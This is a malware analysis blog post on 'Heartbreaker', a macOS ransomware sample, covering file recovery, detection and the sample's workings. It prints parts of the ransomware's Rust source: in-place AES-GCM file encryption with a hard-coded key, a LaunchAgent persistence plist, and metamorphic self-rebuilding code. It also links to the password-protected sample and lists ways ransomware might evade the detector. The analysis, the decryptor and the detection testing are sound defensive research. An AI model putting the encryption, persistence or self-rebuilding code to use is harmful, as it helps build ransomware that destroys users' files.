**objective-see.org · 4 docs · 8 sections** · [Read original ↗](https://objective-see.org/blog/blog_0x8A.html)

# Heartbreaker 💔

> **Context:** A novel macOS ransomware specimen named "Heartbreaker" was discovered on VirusTotal, featuring ad-hoc signed ARM64 Mach-O binaries, self-compiling metamorphic Rust source code, and hardcoded AES-GCM encryption keys.

> **Mental Model:** Behavior-based detection defeats metamorphic file mutations because ransomware must inevitably perform high-entropy file modifications to achieve its objective.

### Key Terms Glossary
- **Endpoint Security Framework:** A C API for monitoring system events for potentially malicious activity, allowing security clients to authorize pending events or receive notifications [Endpoint Security Framework](https://developer.apple.com/documentation/endpointsecurity).
- **Mach-O Binary Format:** The native executable format on macOS organized into segments and sections that hold code, data, and metadata [Mach-O Binary Format](https://developer.apple.com/library/archive/documentation/Performance/Conceptual/CodeFootprint/Articles/MachOOverview.html).
- **include_str! macro:** A Rust macro used to include a UTF-8 encoded file as a string directly into the compiled binary at compile time [include_str! macro](https://doc.rust-lang.org/stable/core/macro.include_str.html).
- **Metamorphism:** A technique where malware automatically rewrites its own source code or binary structure between generations to evade static hash signatures while preserving execution behavior.
- **AES-GCM:** A symmetric authenticated-encryption algorithm providing both confidentiality and data integrity through an authentication tag and unique nonce.

---

### Introduction

![Figure](https://objective-see.org/images/friends/iru.png)

![Figure](https://objective-see.org/images/friends/panw.png)

![Figure](https://objective-see.org/images/friends/jamf.png)

![Figure](https://objective-see.org/images/friends/MoonlockLogoMacPaw.png)

![Figure](https://objective-see.org/images/friends/threatLocker.webp)

![Figure](https://objective-see.org/images/friends/malwarebytes.png)

![Figure](https://objective-see.org/images/friends/iVerify.png)

![Figure](https://objective-see.org/images/friends/huntress.png)

![Figure](https://objective-see.org/images/friends/rippling.png)

![Figure](https://objective-see.org/images/friends/northpole.png)

### Background

Recently, I presented “*Practical Ransomware Detection on macOS (via Maths, Not AI)*” at both [MacSysAdmins](https://www.macsysadmin.se/) and [Virus Bulletin](https://www.virusbulletin.com/conference/vb2026/).

The talk’s abstract describes the presentation well:

> Ransomware remains a serious threat to macOS users, especially as Apple devices continue to gain traction in the enterprise. Despite its many variants, most ransomware shares a fundamental behaviour: rapidly transforming user files into encrypted data. This talk presents a practical, maths-driven approach to generically detecting and stopping ransomware on macOS. While this approach builds on established ideas, it is now far more practical with Apple’s Endpoint Security framework. By leveraging Endpoint Security and entropy-based analysis, we can distinguish benign file activity from encryption and further differentiate encrypted data from compressed data using simple mathematical heuristics. This approach avoids signatures and machine learning, instead relying on observable behaviour and measurable properties of data. We will walk through the implementation in a free, open-source tool, including real-world testing, and demonstrate the approach against macOS ransomware samples. We will also acknowledge limitations and possible avenues for evasion. The result is a lightweight, explainable, and practical method for detecting ransomware on macOS using maths, not AI.

[Practical Ransomware Detection on macOS (via Maths, Not AI)](https://speakerdeck.com/patrickwardle/practical-ransomware-detection-on-macos-via-maths-not-ai)

The talk revisited my earlier research, “[Towards Generic Ransomware Detection](https://objective-see.org/blog/blog_0x0F.html),” which led to the original release of [RansomWhere?](https://objective-see.org/products/ransomwhere.html), a free, open-source tool designed to protect macOS users from, well, ransomware!

The central idea remains just as relevant today: by monitoring for the rapid creation or modification of encrypted files by untrusted processes, we can generically detect most—perhaps even all—macOS ransomware:

![Figure](https://objective-see.org/images/blog/blog_0x8A/1.png)

Though it is not exactly the most sophisticated heuristic, it has held up remarkably well over the years! Best of all, it gave me an excuse to incorporate maths into the presentation:

![Figure](https://objective-see.org/images/blog/blog_0x8A/2.jpeg)

So what was new in my talk? First, thanks to Apple’s Endpoint Security framework, I showed how RansomWhere? can now implement this heuristic far more efficiently and comprehensively. Even cooler, IMHO, was a discussion of Heartbreaker: a previously unknown and undetected ransomware sample targeting macOS that attempts to metamorphically rebuild itself.

In this blog post, we’ll analyze Heartbreaker, recover files encrypted by it, explore its unusual self-rebuilding machinery, and finally pit it against our generic ransomware-detection heuristic.

### Analyzing Heartbreaker

[Heartbreaker](https://github.com/objective-see/Malware/blob/main/HeartBreaker.zip) (password: `infect3d`).

Heartbreaker was originally [uploaded to VirusTotal](https://www.virustotal.com/gui/file/6bdf42a575d2daee3de2530161cb5b1fef6ca78b4abfa74f329d6b6c72890d18) in May 2025. As of this writing, it remains undetected by all of the antivirus engines on the site:

![Figure](https://objective-see.org/images/blog/blog_0x8A/3.png)

It was discovered there by Megan Carney, who will present her hunting approach in “[Lessons from Threat Hunting for Malware Triage](https://objectivebythesea.org/v9/talks.html)” at the upcoming Objective by the Sea v9 conference!

Initial triage reveals an ad hoc-signed ARM64 (Apple silicon) Mach-O binary named `heartbreaker`:

```bash
% file heartbreaker
heartbreaker: Mach-O 64-bit executable arm64

% codesign -dvv heartbreaker
Identifier=heartbreaker-e2c97a640967e3f6
Format=Mach-O thin (arm64)
CodeDirectory v=20400 size=58520 flags=0x20002(adhoc,linker-signed) hashes=1825+0
Signature=adhoc
```

Next, if we extract strings embedded in the `heartbreaker` binary, we encounter the following:

```bash
% strings heartbreaker

Encrypting file:
HEARTBREAKER WARNING!
Your system has been encrypted!
Please send 0.003 BTC ...

[dependencies]
aes-gcm = "0.10.3"
mimicore = { git = "https://github.com/saaaarwar/mimicore" }

Writing source to: modified_source.rs
Writing Cargo.toml to:
Writing build.rs to:
Running cargo build
Saving new executable

Transforming source code
METAMORPHIC_MARKER_START
METAMORPHIC_MARKER_END
```

Interesting! From the strings alone, the binary certainly smells like ransomware. The Rust dependencies also reveal its implementation language, while the `mimicore` dependency and `METAMORPHIC_MARKER_*` strings immediately piqued my interest.

Of course, one should never base an analysis solely on embedded strings. Instead, think of them as signposts that guide further investigation. With that in mind, let’s move into an isolated virtual machine and observe the binary at runtime.

Running [FileMonitor](https://objective-see.org/products/utilities.html#FileMonitor) alongside the sample lets us observe its filesystem activity:

```text
# FileMonitor.app/Contents/MacOS/FileMonitor -filter heartbreaker

"event" : "ES_EVENT_TYPE_NOTIFY_OPEN",
"file" : {
    "destination" : "/Users/user/Downloads/file.txt",
    ...

"event" : "ES_EVENT_TYPE_NOTIFY_WRITE",
"file" : {
    "destination" : "/Users/user/Downloads/file.txt",
    ...

"event" : "ES_EVENT_TYPE_NOTIFY_RENAME",
"file" : {
    "source" : "/Users/user/Downloads/file.txt",
    "destination" : "/Users/user/Downloads/file.txt.heartbreaker",
    ...
```

Specifically, Heartbreaker recursively processes existing files in the user’s `Downloads` directory. For each file, it truncates and overwrites the original contents before renaming the file with a `.heartbreaker` extension.

It also writes a ransom note named `README.txt` to the user’s Desktop and displays a suitably scary warning confirming that the files have been encrypted and demanding payment:

![Figure](https://objective-see.org/images/blog/blog_0x8A/4.png)

Back to static analysis. In the malware’s source code—wait, how did we obtain that? We’ll answer that shortly—we find its core encryption logic:

```rust
let key_str =
String::from("g_w`:D2Xq6Yxez-5{#3mfd=VcB.Qhsub");

let key = aes_gcm::Key::<Aes256Gcm>::from_slice(...);
let cipher = Aes256Gcm::new(key);

fn encrypt_file(path: &PathBuf, cipher: &Aes256Gcm) -> io::Result<()> {
    let mut file = File::open(path)?;
    let mut contents = Vec::new();
    file.read_to_end(&mut contents)?;

    let mut nonce = [0u8; 12];
    OsRng.fill_bytes(&mut nonce);

    let ciphertext = cipher.encrypt(...)?;

    let mut file =
        OpenOptions::new().write(true).truncate(true).open(path)?;

    file.write_all(&nonce)?;
    file.write_all(&ciphertext)?;

    rename(path, new_name)?;
}
```

For each file, Heartbreaker:

- Reads the entire file into memory.
- Generates a fresh 12-byte nonce.
- Encrypts the file’s contents using AES-256-GCM and a hard-coded 32-byte key.
- Truncates the original file.
- Writes the nonce followed by the ciphertext and 16-byte GCM authentication tag.
- Renames the file with a `.heartbreaker` extension.

In other words, each encrypted file has the following layout:

```text
12-byte nonce || ciphertext || 16-byte GCM authentication tag
```

There’s nothing wrong with its choice of AES-GCM. The problem is that Heartbreaker uses the same hard-coded key for every file—and presumably every victim. As we’ll show, this makes it possible to create a decryptor and recover the files without paying the ransom!

### Persistence

Interestingly, Heartbreaker also attempts to persist. This is somewhat unusual for ransomware, as most ransomware simply encrypts the victim’s files, displays its ransom demand, and calls it a day.

Heartbreaker, however, begins its main ransomware routine with a call to `mimicore::add_to_startup()`:

```rust
fn entry() -> Result<(), eframe::Error> {
    mimicore::add_to_startup();

    let key_str =
        String::from("g_w`:D2Xq6Yxez-5{#3mfd=VcB.Qhsub");

    ...
}
```

Though the original `mimicore` source is no longer publicly available (more on this shortly!), strings recovered from the compiled component reveal the persistence mechanism. Specifically, it creates a LaunchAgent at:

```text
~/Library/LaunchAgents/com.network.startup.plist
```

The embedded property-list template contains the following:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC
  "-//Apple//DTD PLIST 1.0//EN"
  "http://www.apple.com/DTDs/PropertyList-1.0.dtd">

<plist version="1.0">
<dict>
    <key>Label</key>
    <string>com.myapp.startup</string>

    <key>ProgramArguments</key>
    <array>
        <string>PATH_TO_HEARTBREAKER</string>
    </array>

    <key>RunAtLoad</key>
    <true/>
</dict>
</plist>
```

At runtime, the `ProgramArguments` is populated with the path of the currently executing Heartbreaker binary. As the Launch Agent specifies `RunAtLoad`, macOS will attempt to execute that binary when the agent is loaded, such as during a subsequent user login.

And why would ransomware want to run again? Existing `.heartbreaker` files are skipped, but persistence would give the malware another opportunity to encrypt any new, restored, or previously inaccessible files added to `~/Downloads`.

One implementation detail is worth noting: Heartbreaker ignores the return value from `mimicore::add_to_startup()`. Thus, a failure to create the Launch Agent does not prevent the malware from continuing with file encryption.

> **Analyst Notes (Under the Hood):**
>
> **Analyst Notes**
>
> * **LaunchAgents vs. Daemons:** User-level LaunchAgents reside in `~/Library/LaunchAgents/` and execute with the permissions of the active user session upon login, making them ideal targets for user-space ransomware that lack root privileges.
> * **RunAtLoad Mechanics:** Setting `<key>RunAtLoad</key><true/>` instructs `launchd` to execute the binary immediately upon loading the job definition, rather than waiting for a scheduled interval or explicit trigger.
> * **Defensive Hunting:** Pivot to endpoint telemetry monitoring file creation events within user Library directories. Look for non-standard `.plist` files dropped by unsigned binaries or unexpected parent processes. Deep telemetry can also leverage the [Endpoint Security Framework](https://developer.apple.com/documentation/endpointsecurity) (`ES_EVENT_TYPE_NOTIFY_CREATE` / `ES_EVENT_TYPE_NOTIFY_WRITE`) to intercept plist drops before `launchd` indexes them.

### Decrypting Heartbreaker

With an understanding of Heartbreaker’s encryption format, we can now write a decryptor.

As we saw in the recovered source, the ransomware uses the following static, hard-coded key:

```text
g_w`:D2Xq6Yxez-5{#3mfd=VcB.Qhsub
```

Because AES-GCM is a symmetric authenticated-encryption algorithm, and because every encrypted file stores its required nonce, recovery is straightforward. The core logic of our decryptor is as follows:

```python
SUFFIX = ".heartbreaker"
KEY = b"g_w`:D2Xq6Yxez-5{#3mfd=VcB.Qhsub"

def decrypt_one(source: Path, apply: bool, overwrite: bool) -> str:
    target = output_path(source)
    blob = source.read_bytes()

    nonce, ciphertext_and_tag = blob[:12], blob[12:]
    plaintext = AESGCM(KEY).decrypt(
        nonce,
        ciphertext_and_tag,
        None
    )
```

The GCM authentication tag provides another useful property: if the key is incorrect or the encrypted file has been damaged, authentication fails instead of silently producing corrupted plaintext.

Let’s run our decryptor against the file encrypted earlier, `Downloads/file.txt.heartbreaker`:

```bash
% python3 decrypt_heartbreaker.py file.txt.heartbreaker
DECRYPTING: file.txt.heartbreaker
RECOVERED:  file.txt.heartbreaker -> file.txt (19 bytes)

% cat file.txt
Aloha dear reader!
```

Neat! No ransom payment required.

> **Analyst Notes (Under the Hood):**
>
> ### Analyst Notes
>
> * **Under the hood (AES-GCM Layout):** The python snippet slices the first 12 bytes (`blob[:12]`) as the initialization vector (nonce) and treats everything after as ciphertext concatenated with the authentication tag. Standard AES-GCM appends a 16-byte authentication tag to the ciphertext. If a file is truncated or padded incorrectly during triage, `AESGCM.decrypt()` immediately raises an `InvalidTag` exception rather than outputting garbage data.
> * **Tradecraft & Normal vs. Abnormal:** Hardcoding symmetric keys directly into source code (`KEY = b"..."`) completely undermines the confidentiality guarantees of encryption. Threat intel teams can leverage this exact flaw to write lights-out, autonomous decryption scripts without needing the operator's command-and-control infrastructure.
> * **Go deeper:** When analyzing compiled binaries that utilize embedded keys or strings directly embedded at compile time, check for language-specific mechanisms like [`include_str in core - Rust`](https://doc.rust-lang.org/stable/core/macro.include_str.html) which compile external assets directly into the data segments of the binary.

### Metamorphism?

Up to this point, Heartbreaker is not especially sophisticated—particularly because its victims’ files can be recovered using a key embedded in the malware. Now, however, comes an interesting twist: metamorphism.

**Metamorphism:** A technique in which malware rewrites its own code so that each new generation looks different while retaining substantially the same behavior.

Recall that the embedded strings included `"Saving new executable"`, `"Transforming source code"`, `"METAMORPHIC_MARKER_START"`, and `"METAMORPHIC_MARKER_END"`.

The relevant logic begins in a function named `rewrite`:

![Figure](https://objective-see.org/images/blog/blog_0x8A/5.png)

The first surprise is that the malware contains its own source code. Specifically, Rust’s `include_str!` macro embeds the contents of `main.rs` and `build.rs` directly into the compiled Mach-O at build time:

```rust
fn rewrite() -> std::io::Result<()> {
    let source = include_str!("main.rs");
    let build_script = include_str!("../build.rs");

    ...

    mimicore::morph(
        &source,
        &cargo_toml,
        &build_script,
        15,
        exe_name,
    )?;

    Ok(())
}
```

This explains how we recovered the malware’s original Rust source from the compiled binary: it was not reconstructed through decompilation, but deliberately stored inside the Mach-O as data.

The `rewrite` function also reconstructs a `Cargo.toml` containing the dependencies required to rebuild the malware, then passes it—along with the embedded `main.rs` and `build.rs`—to `mimicore::morph()`.

Heartbreaker reaches this logic automatically during normal execution. It first attempts persistence, encrypts files, writes its ransom note, and displays the ransom window. When that window closes, control returns to `main()`, which checks whether Rust is installed and then invokes `rewrite()`. If there were no eligible files to encrypt, the GUI is skipped and the rebuilding attempt begins immediately.

If Cargo is unavailable, Heartbreaker even attempts to install Rust before continuing. Subtle it is not.

Unfortunately, the referenced `mimicore` repository is no longer publicly available. However, another repository belonging to the same author, [metacore](https://github.com/saaaarwar/metacore), remains online:

![Figure](https://objective-see.org/images/blog/blog_0x8A/6.png)

As described by its author, `metacore` is “a dynamic and extensible framework for generating and transforming Rust source code with built-in support for randomization and junk code insertion with helper functions.”

Both operate on Rust source enclosed by identical “METAMORPHIC_MARKER_START” and “METAMORPHIC_MARKER_END” delimiters, remove previously generated junk code, randomize identifiers, insert new junk functions, construct a temporary Cargo project, and compile the transformed source using: cargo build –release.

They also expose matching APIs and contain near-identical build and executable-replacement logic. Most tellingly, the ostensibly generic metacore source retains an error message suggesting that the user rerun sudo./heartbreaker.

Still, because the original mimicore repository is no longer available, the surviving public Git history does not definitively prove a formal rename or direct lineage.

Artifacts recovered from the compiled `mimicore` component, together with the closely related `metacore` source, give us a pretty good idea of how Heartbreaker’s metamorphic rebuilding was designed to work.

Again, `metacore` is not necessarily the exact version of `mimicore` compiled into Heartbreaker. Still, the shared APIs, markers, diagnostic messages, and overall design make its source quite useful for understanding the process.

First, the framework locates the portion of `main.rs` enclosed by the metamorphic markers:

```rust
let marker_start = "// METAMORPHIC_MARKER_START";
let marker_end = "// METAMORPHIC_MARKER_END";

let start_idx = source_code
    .find(marker_start)
    .ok_or_else(|| io::Error::new(
        io::ErrorKind::Other,
        "Marker start not found"
    ))?;

let end_idx = source_code
    .find(marker_end)
    .ok_or_else(|| io::Error::new(
        io::ErrorKind::Other,
        "Marker end not found"
    ))?;

let before = &source_code[..start_idx];
let marker_content =
    &source_code[start_idx + marker_start.len()..end_idx];
```

Code outside this region is preserved, while the code between the markers becomes the framework’s metamorphic playground.

Before generating a new variant, the framework first removes artifacts inserted during the previous transformation. For example, the following regular expression identifies generated functions whose names begin with `func_`:

```rust
let re_junk_function = Regex::new(
    r"fn\s+func_\w+\s*\([^)]*\)\s*\{
      [^{}]*(?:\{[^{}]*\}[^{}]*)*
    \}"
).unwrap();

let mut cleaned_content = marker_content.to_string();

cleaned_content = re_junk_function
    .replace_all(&cleaned_content, "")
    .to_string();
```

The current `metacore` source also removes previously inserted control-flow constructs and randomly generated `_var*` variables. In other words, each generation is first stripped back toward its original functional code before a fresh collection of mutations is applied. This prevents the source from continually ballooning with junk from every previous build.

Next comes identifier randomization. The current `metacore` implementation looks for specially prefixed variables and replaces them with newly generated names:

```rust
let mut replacements = HashMap::new();

for cap in RE_VAR.captures_iter(&cleaned_content) {
    let var_name = &cap[0];

    replacements.insert(
        var_name.to_string(),
        format!("w_{}", _generate_random_ident("")),
    );
}

let mut modified_source = cleaned_content.to_string();

for (old, new) in &replacements {
    modified_source = modified_source.replace(old, new);
}
```

Heartbreaker’s compiled version of `mimicore` uses the prefix `r_` rather than the `w_` found in the public `metacore` source. This explains the rather ugly randomized names found throughout Heartbreaker’s embedded source:

```rust
r_icEjsT1YtgAvu
r_akBqed
r_rDX7yjI3
r_TzUgnNR02NxZOF
```

The framework then generates new junk functions. The implementation is refreshingly straightforward:

```rust
fn _generate_junk_function() -> String {
    let name =
        format!("func_{}", _generate_random_ident(""));

    let mut rng = thread_rng();
    let num_ops = rng.gen_range(2..6);

    let operations: Vec<String> = (0..num_ops)
        .map(|_| _generate_random_operation())
        .collect();

    format!(
        "fn {}() {{\n    {}\n}}",
        name,
        operations.join("\n    ")
    )
}
```

Heartbreaker asks `mimicore` to create 15 such functions during each transformation. This is why the recovered source ends with functions such as:

```rust
fn func_R5w8SAxK() {
    let var_geH59C6eXtSpC = 0.13;
    let var_GDpbWZwYAH = -1319025521;
}

fn func_78VGXqSDPEcZl() {
    // tx&boll^6!k^0*xe0y8#q57rsk*7muvx%vygcje
    let var_O3iwgwSK2X2L = 1819096504;
    let var_WB8XHpctySKj = 0.37;
    let var_K5fGYNLiY21nf = "str_HapSrScmfQp";
}
```

These functions don’t perform any ransomware-related work. Their purpose is simply to make the source—and (well for the malware) hopefully the resulting binary—look different from the previous generation.

The public `metacore` code also applies control-flow transformations before combining the real and junk functions. Finally, it shuffles their order:

```rust
let mut all_functions = obfuscated_functions;
all_functions.extend(junk_functions);

all_functions.shuffle(&mut thread_rng());

let mut new_content = String::new();

for (_, function_body) in &all_functions {
    new_content.push_str(function_body.trim());
    new_content.push_str("\n\n");
}
```

Once the source has been transformed, the framework creates a temporary Cargo project. It writes the modified source to `src/main.rs`, then adds the reconstructed `Cargo.toml` and embedded `build.rs`:

```rust
let src_dir = temp_dir.join("src");
fs::create_dir_all(&src_dir)?;

fs::write(
    src_dir.join("main.rs"),
    modified_source
)?;

fs::write(
    temp_dir.join("Cargo.toml"),
    cargo_toml_content
)?;

fs::write(
    temp_dir.join("build.rs"),
    build_rs_content
)?;
```

From there, building the new variant is as subtle as you might expect:

```rust
let mut build_command = Command::new("cargo");

build_command
    .arg("build")
    .arg("--release")
    .current_dir(&temp_dir);

let mut child = build_command.spawn()?;
let status = child.wait()?;
```

Assuming compilation succeeds, the framework locates the newly built executable and attempts to swap it with the currently running binary. It first renames the original executable to a temporary path:

```rust
let exe_path = env::current_exe()?;
let temp_exe_path = exe_path.with_extension("tmp");

fs::rename(&exe_path, &temp_exe_path)?;
```

It then copies the newly compiled variant into the original location and restores its executable permissions:

```rust
fs::copy(&new_exe, &exe_path)?;

fs::set_permissions(
    &exe_path,
    fs::Permissions::from_mode(0o755),
)?;
```

This isn’t necessarily a one-time transformation. The modified source retains Heartbreaker’s original `include_str!` calls, so compiling it embeds the newly modified `main.rs` and `build.rs` inside the replacement Mach-O. That new generation therefore carries the source needed to rewrite and rebuild itself again the next time it runs.

```text
embedded source₀
       ↓
transform and compile
       ↓
binary₁ embeds source₁
       ↓
transform and compile
       ↓
binary₂ embeds source₂
```

Once the build completes, the framework renames the original executable with a `.tmp` extension and copies the newly compiled binary into its place. Finally, it removes the old `.tmp` executable. If replacement fails after the original was renamed, the framework attempts to restore it.

Of course, Heartbreaker’s actual behavior remains largely unchanged. It still encrypts the same files, uses the same key, displays the same ransom demand, persists in the same manner, and attempts to rebuild itself again.

One especially amusing artifact remains in the current `metacore` source. If replacement repeatedly fails, it prints the following supposedly generic error message:

```text
Try running the program as administrator
(e.g., `sudo ./heartbreaker`).
```

Did the author forget to clean that up during the transition from `mimicore` to `metacore`?

> **Analyst Notes (Under the Hood):**
>
> - **Under the hood:** The Mach-O binary format relies on specific load commands and segments to execute code; embedding entire source trees via `include_str!` stores raw UTF-8 string data directly within a read-only data section of the binary, allowing compiled code to read its own implementation at runtime [Overview of the Mach-O Executable Format](https://developer.apple.com/library/archive/documentation/Performance/Conceptual/CodeFootprint/Articles/MachOOverview.html).
> - **Tradecraft & Normal vs. Abnormal:** Legitimate compilers require explicit developer intervention, build toolchains (`cargo`), and source repositories. When a compiled binary spawns subprocesses to invoke `cargo build --release` inside temporary directories, drops a Rust toolchain dependency stack, and overwrites its own execution path (`current_exe`), it exhibits living-off-the-land software development behavior unique to polymorphic generators.
> - **Go deeper:** macOS security monitoring can intercept these anomalous file creation events and process spawns via the [Endpoint Security Framework](https://developer.apple.com/documentation/endpointsecurity), catching unauthorized modifications to Mach-O binaries in real-time.
> - **Never forget / Go deeper:** Look for child process execution anomalies where user-space binaries invoke compilation utilities (`rustc`, `cargo`, `gcc`) from unexpected working directories like `/var/folders/` or `/tmp/`.

### RansomWhere? vs. Heartbreaker

Heartbreaker is a useful test of RansomWhere? precisely because the tool’s detection logic contains no Heartbreaker-specific signatures or prior knowledge of the sample. Moreover, Heartbreaker was designed to change its static binary identity through recompilation.

RansomWhere?, however, is behavior-based. It monitors for an untrusted process rapidly creating or modifying files whose contents appear encrypted. Using Endpoint Security’s modified-file close events means the heuristic also covers ransomware such as Heartbreaker that truncates and rewrites existing files in place rather than simply creating new encrypted copies.

So, how does RansomWhere? fare?

![Figure](https://objective-see.org/images/blog/blog_0x8A/7.png)

No surprises—at least not to me! RansomWhere? observes Heartbreaker rapidly transforming files into high-entropy, statistically random-looking data, suspends the process, and alerts the user.

Because the detection is based on the malware’s impact rather than its hash, the metamorphic rebuilding is largely irrelevant. Heartbreaker may change how its binary looks, but to ransom a victim it must still encrypt the victim’s files.

Before wrapping up, however, it is important to reiterate that no security tool is a panacea. In my talks—and in the original post—I sought to clearly articulate the limitations of this approach:

![Figure](https://objective-see.org/images/blog/blog_0x8A/8.png)

RansomWhere?’s heuristic is inherently reactive: a small number of files may be encrypted before the threshold is reached and the process is suspended. Legitimate software can also create encrypted data, so process trust and user-approved exceptions remain important for controlling false positives.

A determined attacker who specifically targets RansomWhere?’s implementation will also likely find a bypass. For example, ransomware might encrypt files slowly enough to avoid a time-based threshold, transform ciphertext before writing it, operate through a trusted child process, target files too small for reliable statistical classification, or exploit gaps in process attribution.

Such evasions generally impose costs of their own: slower encryption, additional code and complexity, larger output, or new process and filesystem activity. Those side effects may create other opportunities for detection, but they do not eliminate the need for layered defenses, least privilege, and reliable offline backups.

> **Analyst Notes (Under the Hood):**
>
> **Analyst Notes**
>
> * **Under the hood:** macOS behavioral monitoring engines like RansomWhere? leverage the [Endpoint Security Framework](https://developer.apple.com/documentation/endpointsecurity) (`ESF`), utilizing authorization and notification callbacks. Specifically, monitoring modified-file close events relies on tracking file descriptor closure (`ES_EVENT_TYPE_NOTIFY_CLOSE`) to inspect file state modifications post-write, avoiding the high overhead of intercepting every individual `write()` syscall.
> * **Tradecraft & Normal vs. Abnormal:** Ransomware operators tune throughput to evade time-based velocity thresholds (e.g., maximum files encrypted per second). A seasoned defender looks for anomalous bulk I/O patterns combined with sudden entropy spikes using Shannon entropy calculations on modified blocks, which separates standard archival utilities from destructive payloads.
> * **Never forget / Go deeper:** Behavioral heuristics targeting post-write modifications are inherently reactive. They cannot prevent the initial loss of the threshold file count; defense-in-depth requires immutable snapshots or offline backups as a final control plane.

> **Reader Clarifications:**
>
> * **Q:** What specific Endpoint Security framework event or callback tracks modified-file close events to catch files being truncated and rewritten in place?
>   **A:** The Endpoint Security framework tracks modified-file close events using the `ES_EVENT_TYPE_NOTIFY_CLOSE` event with the modify flag set to true, as discussed in [Endpoint Security](https://developer.apple.com/forums/tags/endpointsecurity?sortBy=replies&sortOrder=asc&open-dropdown=true). This event catches files being truncated and rewritten in place without requiring the tool to inspect every individual write system call.

### Takeaways

Heartbreaker is unlikely to pose a major real-world threat in its current form. It only targets files under `~/Downloads`, lacks awareness of macOS privacy protections, embeds a universal recovery key, depends on a now-unavailable build framework, and performs an exceptionally noisy Rust installation and compilation workflow. Its disabled “Decrypt Files” button does not actually recover anything, either.

As a research specimen, however, it is pretty interesting (wellll, at least to me!).

First, Heartbreaker demonstrates an unusual approach to metamorphism on macOS. Rather than decrypting or rewriting its machine code in memory, it carries its own Rust source, transforms that source, invokes the native build toolchain, and attempts to replace itself with the result. Because each generation embeds its newly transformed source, the design can—in principle—continue across executions.

Second, it illustrates the limitations of relying on hashes and overly brittle static signatures. A successful rebuild changes the bytes of the Mach-O, and therefore its cryptographic hash, without meaningfully changing what the program does. Detection strategies that depend solely on one known sample will always struggle with this kind of mutation.

Third, it also illustrates the limits of metamorphism. Heartbreaker can rename variables, generate junk functions, shuffle source, and produce a different binary, but none of that changes the behavior required to achieve its objective. It must still open user files, overwrite them with encrypted data, rename them, establish persistence, and display its ransom demand. Those actions remain visible to Endpoint Security and other behavioral monitoring systems.

Finally, Heartbreaker validates the central premise behind RansomWhere?: ransomware families, implementations, and binary identities may change, but the fundamental impact behavior remains remarkably stable. By focusing on the rapid creation or modification of encrypted files by an untrusted process, defenders can detect previously unknown ransomware without first requiring a sample-specific signature.

Of course, this doesn’t mean signatures are useless, nor that a single heuristic can stop every attack. As always, the best defense is a layered one.

Still, Heartbreaker can rewrite its source, rebuild its binary, and change its hash—but to ransom a Mac, it ultimately has to encrypt the user’s files. And that’s where we catch it.

If you’re into macOS security research like this, I’d love to invite you to “[Objective by the Sea](https://objectivebythesea.org/v9/index.html),” our Apple security conference. The talks have been announced and tickets are now on sale! Best of all, it’s in Hawaii! 🌴

[Objective by the Sea (#OBTS) v9](https://objectivebythesea.org/v9/index.html)

---

## 2. Primitive Transfer Bridge
- **macOS:** Transitioning from fragile static file hashes or developer signing certificates to behavior-based Endpoint Security monitors that catch high-entropy file churn in real time.
- **AWS / IAM / Cloud:** Moving away from static, long-lived access keys and hardcoded secrets toward ephemeral, role-based STS credentials and automated integrity verification for deployment assets.
- **SaaS / Enterprise Apps:** Replacing simplistic user-agent or IP allowlists with continuous, behavior-based anomaly detection that flags unusual data export velocities regardless of valid credentials.

## 3. Safe Personal-Mac Lab (5–10 Min)
```bash
python3 -m venv /tmp/lab_venv && /tmp/lab_venv/bin/pip install -q cryptography
cat << 'EOF' > /tmp/lab_demo.py
import os
from pathlib import Path
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

# Simulate Heartbreaker's static encryption pattern using stdlib/cryptography
key = b"g_w`:D2Xq6Yxez-5{#3mfd=VcB.Qhsub"
aesgcm = AESGCM(key)
nonce = os.urandom(12)

test_file = Path("/tmp/test_target.txt")
test_file.write_text("Confidential enterprise data to be encrypted.")

# Encrypt in place (similar to ransomware file transformation)
plaintext = test_file.read_bytes()
ciphertext = aesgcm.encrypt(nonce, plaintext, None)
encrypted_blob = nonce + ciphertext
test_file.with_suffix(".heartbreaker").write_bytes(encrypted_blob)
test_file.unlink()

# Recover / Decrypt
blob = test_file.with_suffix(".heartbreaker").read_bytes()
recovered = aesgcm.decrypt(blob[:12], blob[12:], None)
print(f"Successfully decrypted payload: {recovered.decode()}")

# Cleanup generated artifacts
test_file.with_suffix(".heartbreaker").unlink(missing_ok=True)
EOF
/tmp/lab_venv/bin/python /tmp/lab_demo.py
rm -rf /tmp/lab_demo.py /tmp/lab_venv
```

---
## 4. Verified Sources & Further Reading
- **Endpoint Security Framework**: [https://developer.apple.com/documentation/endpointsecurity.md](https://developer.apple.com/documentation/endpointsecurity)
- **Mach-O Binary Format**: [Overview of the Mach-O Executable Format](https://developer.apple.com/library/archive/documentation/Performance/Conceptual/CodeFootprint/Articles/MachOOverview.html)
- **include_str! macro**: [include_str in core - Rust](https://doc.rust-lang.org/stable/core/macro.include_str.html)
- **What specific Endpoint Security framework event or callback **: [Endpoint Security](https://developer.apple.com/forums/tags/endpointsecurity?sortBy=replies&sortOrder=asc&open-dropdown=true)
